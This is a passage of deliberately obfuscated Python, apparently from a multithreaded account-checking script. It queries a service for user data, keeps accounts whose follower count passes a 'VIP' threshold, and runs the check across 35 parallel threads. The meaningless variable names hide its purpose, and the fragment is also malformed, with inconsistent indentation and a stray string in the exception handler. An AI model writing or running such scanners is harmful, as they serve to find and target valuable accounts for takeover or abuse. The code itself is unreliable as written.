      B7E68[B7E36] = B7E30.json().get('data', {}).get('user', {})
      B7E67 = B7E68.get(B7E36,{})
      B7E70 = B7E67.get('follower_count', None)
      if B7E70 >= int(VIP_FOLLOWERS):
	      B7E33 = B7E36 + B7E91
	      B7E85(B7E33)
          
  except Exception as e:''
  finally:
  	B7E19.close()

    
VIP_THREADS = []
def VIP_RUNNER():
    
    for i in range(35):
        B7E96 = threading.Thread(target=B7E90)
        B7E96.start()
        VIP_THREADS.append(B7E96)

    for B7E96 in VIP_THREADS:
        B7E96.join()
VIP_RUNNER()